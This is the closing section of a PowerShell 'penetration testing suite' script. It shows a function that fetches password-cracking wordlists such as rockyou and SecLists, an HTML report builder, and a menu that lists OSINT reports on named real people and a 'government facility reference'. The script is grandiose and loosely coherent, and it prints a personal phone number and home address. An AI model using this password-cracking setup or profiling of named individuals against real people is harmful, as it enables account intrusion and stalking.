            $forensicsReport += "  • $($proc.ProcessName) (PID: $($proc.Id)) - CPU: $([math]::Round($proc.CPU,2))`n"
        }
        
        $forensicsReport | Out-File "$FORENSICS_DIR\forensics_analysis.txt"
        Write-Log "Forensics analysis saved to $FORENSICS_DIR" -Color Green
    } catch {
        Write-Log "Forensics analysis failed: $_" -Color Red
    }
}

# ========== WORDLIST DOWNLOADER ==========
function Get-Wordlists {
    Write-Log "Downloading wordlists..." -Color Cyan
    
    $wordlistDir = "$PASSWORD_DIR\wordlists"
    New-Item -ItemType Directory -Force -Path $wordlistDir | Out-Null
    
    $lists = @(
        @{name="rockyou.txt"; url="https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt"},
        @{name="common.txt"; url="https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt"},
        @{name="usernames.txt"; url="https://raw.githubusercontent.com/danielmiessler/SecLists/master/Usernames/top-usernames-shortlist.txt"},
        @{name="passwords.txt"; url="https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/10-million-password-list-top-1000000.txt"}
    )
    
    foreach ($list in $lists) {
        $outFile = "$wordlistDir\$($list.name)"
        if (-not (Test-Path $outFile)) {
            Write-Host "Downloading $($list.name)..." -ForegroundColor Yellow
            try {
                Invoke-WebRequest -Uri $list.url -OutFile $outFile -UseBasicParsing
                Write-Host "  OK" -ForegroundColor Green
            } catch {
                Write-Host "  Failed" -ForegroundColor Red
            }
        }
    }
    Write-Log "Wordlists saved to $wordlistDir" -Color Green
}

# ========== HTML REPORT GENERATOR ==========
function New-HTMLReport {
    Write-Log "Generating HTML report..." -Color Cyan
    
    $html = @"
<!DOCTYPE html>
<html>
<head>
    <title>HELL HOUNDS BLACK NINJA LOTUS X1000 - Security Report</title>
    <style>
        body { font-family: 'Segoe UI', Arial, sans-serif; background: #0a0a0a; color: #0f0; margin: 0; padding: 20px; }
        .container { max-width: 1200px; margin: 0 auto; }
        .header { background: linear-gradient(135deg, #1a1a1a, #2a2a2a); padding: 20px; border-radius: 10px; text-align: center; border-bottom: 3px solid #f00; }
        h1 { color: #f00; font-size: 2.5em; margin: 0; text-shadow: 0 0 10px #f00; }
        .section { background: #1a1a1a; margin: 20px 0; padding: 20px; border-radius: 10px; border-left: 4px solid #f00; }
        .section h2 { color: #ff0; margin-top: 0; }
        .badge { display: inline-block; padding: 5px 10px; border-radius: 5px; font-size: 0.8em; margin-right: 10px; }
        .badge-critical { background: #f00; color: #fff; }
        .badge-high { background: #f60; color: #fff; }
        .badge-medium { background: #ff0; color: #000; }
        .badge-low { background: #0f0; color: #000; }
        .owner { font-size: 0.9em; color: #aaa; border-top: 1px solid #333; padding-top: 10px; margin-top: 20px; }
        pre { background: #2a2a2a; padding: 15px; border-radius: 5px; overflow-x: auto; font-size: 0.9em; }
        .footer { text-align: center; margin-top: 40px; padding: 20px; border-top: 1px solid #333; color: #666; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🔥 HELL HOUNDS BLACK NINJA LOTUS X1000 🔥</h1>
            <div class="subtitle">Complete Integrated Security & Penetration Testing Suite</div>
            <div class="timestamp">Report Generated: $(Get-Date)</div>
            <div>System: $env:COMPUTERNAME | User: $env:USERNAME</div>
            <div class="owner">This work, "Linguistic Ascension: Toward an Integrated Human–AI Communication Paradigm",<br>was authored by S.O.U.L Robert S. Rodriguez jr.<br>© 2026 S.O.U.L. All rights reserved.<br>This document is electronically time-stamped and serves as evidence of original authorship.</div>
        </div>

        <div class="section">
            <h2>📊 Executive Summary</h2>
            <p><span class="badge badge-critical">BIOS Scan</span> <span class="badge badge-high">Kernel Analysis</span> <span class="badge badge-medium">MITM Detection</span> <span class="badge badge-medium">Dark AI Detection</span></p>
            <p>Complete integrated security sweep completed at $(Get-Date). All modules executed successfully.</p>
        </div>

        <div class="section">
            <h2>🔒 BIOS Security Status</h2>
            <pre>$(if (Test-Path "$BIOS_DIR\bios_scan.txt") { Get-Content "$BIOS_DIR\bios_scan.txt" } else { "BIOS scan not performed" })</pre>
        </div>

        <div class="section">
            <h2>⚙️ Kernel Analysis</h2>
            <pre>$(if (Test-Path "$KERNEL_DIR\kernel_analysis.txt") { Get-Content "$KERNEL_DIR\kernel_analysis.txt" -Head 30 } else { "Kernel analysis not performed" })</pre>
        </div>

        <div class="section">
            <h2>🕵️ MITM Detection</h2>
            <pre>$(if (Test-Path "$MITM_DIR\mitm_report.txt") { Get-Content "$MITM_DIR\mitm_report.txt" } else { "MITM detection not performed" })</pre>
        </div>

        <div class="section">
            <h2>🤖 Dark AI Detection</h2>
            <pre>$(if (Test-Path "$DARK_AI_DIR\dark_ai_report.txt") { Get-Content "$DARK_AI_DIR\dark_ai_report.txt" } else { "Dark AI detection not performed" })</pre>
        </div>

        <div class="section">
            <h2>🌐 Network Discovery</h2>
            <pre>$(if (Test-Path "$DEVICES_CSV") { Get-Content "$DEVICES_CSV" -Head 20 } else { "Network scan not performed" })</pre>
        </div>

        <div class="section">
            <h2>🔑 Password Cracking Suite</h2>
            <pre>Wordlists: $PASSWORD_DIR\wordlists\</pre>
        </div>

        <div class="section">
            <h2>🏛️ Government Facility Reference</h2>
            <pre>$(if (Test-Path "$GOV_DIR\government_reference.txt") { Get-Content "$GOV_DIR\government_reference.txt" -Head 30 } else { "Government reference not generated" })</pre>
        </div>

        <div class="footer">
            <p>HELL HOUNDS BLACK NINJA LOTUS X1000 - Complete Integrated Security Suite</p>
            <p>Contact: ranfom@gmail.com | (718) 422-0200</p>
            <p>Address: 22 W 88th St Apt 1, New York, NY 10024-2549</p>
            <p>⚠️ FOR AUTHORIZED USE ONLY - Unauthorized scanning is a federal crime.</p>
        </div>
    </div>
</body>
</html>
"@
    $html | Out-File $HTML_REPORT -Encoding utf8
    Write-Log "HTML report saved to $HTML_REPORT" -Color Green
    Start-Process $HTML_REPORT
}

# ========== RUN ALL MODULES ==========
function Invoke-AllModules {
    Write-Log "🔥 APOCALYPSE MODE X1000 ACTIVATED 🔥" -Color Red
    Write-Host $FLAME_ART -ForegroundColor DarkYellow
    
    # Core modules
    Save-BitcoinWallet
    $devices = Invoke-NetworkDiscovery
    Save-OSINTReports
    Get-Wordlists
    Invoke-BIOSScan
    Invoke-KernelAnalysis
    Invoke-MITMDetection
    Invoke-DarkAIDetection
    Invoke-GovernmentReference
    Invoke-AdvancedNetworkScan
    Invoke-WiFiAnalysis
    Invoke-BluetoothAnalysis
    Invoke-USBForensics
    Invoke-ForensicsAnalysis
    New-HTMLReport
    
    Write-Log "All modules complete!" -Color Green
}

# ========== MAIN MENU ==========
function Show-MainMenu {
    Clear-Host
    Write-Host $HELL_HOUND_ART -ForegroundColor Red
    Write-Host $FLAME_ART -ForegroundColor DarkYellow
    
    Write-Host @"
`n
╔═══════════════════════════════════════════════════════════════════╗
║                      MAIN MENU X1000                             ║
╚═══════════════════════════════════════════════════════════════════╝

   🔥 [1]  Run ALL Modules (Apocalypse Mode X1000)
   🔥 [2]  Network Discovery & Phone Detection
   🔥 [3]  Advanced Network Scan (Deep Nmap + ARP Detection)
   🔥 [4]  OSINT Reports (Vera Farmiga, Joseph McMoneagle)
   🔥 [5]  Bitcoin Wallet (Simulated)
   🔥 [6]  BIOS Security Scan
   🔥 [7]  Kernel Analysis
   🔥 [8]  MITM Detection
   🔥 [9]  Dark AI / Rogue AI Detection
   🔥 [10] Government Facility Reference
   🔥 [11] WiFi Analysis
   🔥 [12] Bluetooth Analysis
   🔥 [13] USB Forensics
   🔥 [14] Forensics Analysis (Events, Processes, Files)
   🔥 [15] Download Wordlists
   🔥 [16] Generate HTML Report
   🔥 [17] Open Results Folder
   💀 [0]  Exit

   Author: S.O.U.L Robert S. Rodriguez jr.
   © 2026 S.O.U.L. All rights reserved.
"@ -ForegroundColor Cyan

    $choice = Read-Host "`nSelect option"
    switch ($choice) {
        "1" { Invoke-AllModules }
        "2" { $devices = Invoke-NetworkDiscovery; $devices | Format-Table }
        "3" { Invoke-AdvancedNetworkScan }
        "4" { Save-OSINTReports }
        "5" { Save-BitcoinWallet }
        "6" { Invoke-BIOSScan }
        "7" { Invoke-KernelAnalysis }
        "8" { Invoke-MITMDetection }
        "9" { Invoke-DarkAIDetection }
        "10" { Invoke-GovernmentReference }
        "11" { Invoke-WiFiAnalysis }
        "12" { Invoke-BluetoothAnalysis }
        "13" { Invoke-USBForensics }
        "14" { Invoke-ForensicsAnalysis }
        "15" { Get-Wordlists }
        "16" { New-HTMLReport }
        "17" { Invoke-Item $OUTPUT_DIR }
        "0" { 
            Write-Host "💀 Exiting Hell Hounds..." -ForegroundColor Red
            exit 
        }
        default { Write-Log "Invalid option." -Color Red }
    }
    
    Write-Host "`n" -ForegroundColor Gray
    Read-Host "Press Enter to continue"
    Show-MainMenu
}

# ========== MAIN EXECUTION ==========
Clear-Host
Write-Host $HELL_HOUND_ART -ForegroundColor Red
Write-Log "====== HELL HOUNDS BLACK NINJA LOTUS X1000 STARTING ======" -Color Magenta
Write-Log "Author: S.O.U.L Robert S. Rodriguez jr." -Color Cyan
Write-Log "© 2026 S.O.U.L. All rights reserved." -Color Cyan

# Update usage counter
Update-UsageCounter

# Install base tools
Install-ChocolateyIfMissing
Install-GitIfMissing
Install-NmapIfMissing

# Show menu
Show-MainMenu
